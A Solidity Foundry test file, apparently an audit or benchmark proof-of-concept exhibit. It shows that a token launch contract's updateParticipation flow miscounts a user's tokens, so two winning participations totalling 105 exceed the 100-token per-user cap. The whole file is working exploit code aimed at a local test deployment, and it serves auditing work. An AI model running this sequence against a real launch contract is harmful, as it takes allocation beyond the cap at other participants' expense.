// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_252_L09_r1 is ExhibitHarness {
    address internal attacker;
    bytes32 internal groupId = keccak256("exploit-group");
    bytes32 internal userId = keccak256("exploit-user");
    uint256 internal constant UNIT = 1e18;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        // Fund attacker with currency (normal setup, admin holds supply)
        vm.prank(admin.addr);
        currency.transfer(attacker, 1000 * UNIT);

        _createGroup();

        bytes32 p1 = keccak256("p1");
        bytes32 p2 = keccak256("p2");
        bytes32 p3 = keccak256("p3");

        _participate(attacker, p1, 10 * UNIT);
        _update(attacker, p1, p2, 5 * UNIT);
        _participate(attacker, p3, 100 * UNIT);

        // userTokens is corrupted: actual tokens are 5 + 100 = 105, but recorded is 100
        uint256 recorded = launch.getUserTokensByLaunchGroup(groupId, userId);
        assertEq(recorded, 100 * UNIT, "userTokens should be corrupted to 100");

        // Operator finalizes both participations as winners
        bytes32[] memory winners = new bytes32[](2);
        winners[0] = p2;
        winners[1] = p3;
        vm.prank(operator);
        launch.finalizeWinners(groupId, winners);

        uint256 sold = launch.getTokensSoldByLaunchGroup(groupId);
        assertEq(sold, 105 * UNIT, "winner allocation should be 105");
        assertGt(sold, 100 * UNIT, "maxTokenAmountPerUser bypassed");
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({
            tokenPriceBps: 2 * 10 ** currency.decimals(),
            isEnabled: true
        });
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 1000 * UNIT,
            minTokenAmountPerUser: 0,
            maxTokenAmountPerUser: 100 * UNIT,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
    }

    function _participate(address user, bytes32 pid, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: pid,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(address user, bytes32 prevPid, bytes32 newPid, uint256 tokenAmount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: prevPid,
            newLaunchParticipationId: newPid,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user);
        launch.updateParticipation(req, sig);
    }
}
